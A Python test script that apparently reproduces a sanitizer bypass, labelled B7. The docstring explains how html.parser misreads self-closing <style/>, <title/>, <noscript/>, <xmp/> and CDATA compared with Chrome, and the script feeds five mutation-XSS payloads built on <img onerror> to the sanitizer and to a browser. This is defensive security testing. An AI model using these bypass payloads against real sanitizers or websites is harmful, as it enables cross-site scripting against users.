"""B7 (pre-existing, tokenizer): html.parser does not switch to raw text / RCDATA for a self-closing <style/>,
<title/>, <noscript/>, <xmp/> (a browser ignores the "/" on a non-void HTML element and does), and reads
<![CDATA[ in HTML content as a CDATA section to "]]>" (a browser: a bogus comment ending at the first ">").
In every case the gate sees an attribute or CDATA text where Chrome sees a live <img onerror>."""
import os
from _gate import show
HEAD = '<!doctype html><html><head><meta charset="utf-8"><title>t</title></head><body>'
J = 'document.body.dataset.pwned=1'
cases = {
    "style_selfclose": f'<style/><a title="</style><img src=x onerror={J}>"></a>',
    "title_selfclose": f'<title/><a title="</title><img src=x onerror={J}>"></a>',
    "noscript_selfclose": f'<noscript/><a title="</noscript><img src=x onerror={J}>"></a>',
    "xmp_selfclose": f'<xmp/><a title="</xmp><img src=x onerror={J}>"></a>',
    "cdata_in_html_content": f'<div><![CDATA[><img src=x onerror={J}>]]></div>',
}
for k, v in cases.items():
    page = HEAD + v + '</body></html>'
    show(k, page)
    if not os.environ.get("NOCHROME"):
        from _chrome import run
        print("   chrome handler ran:", run(page)["pwned"])
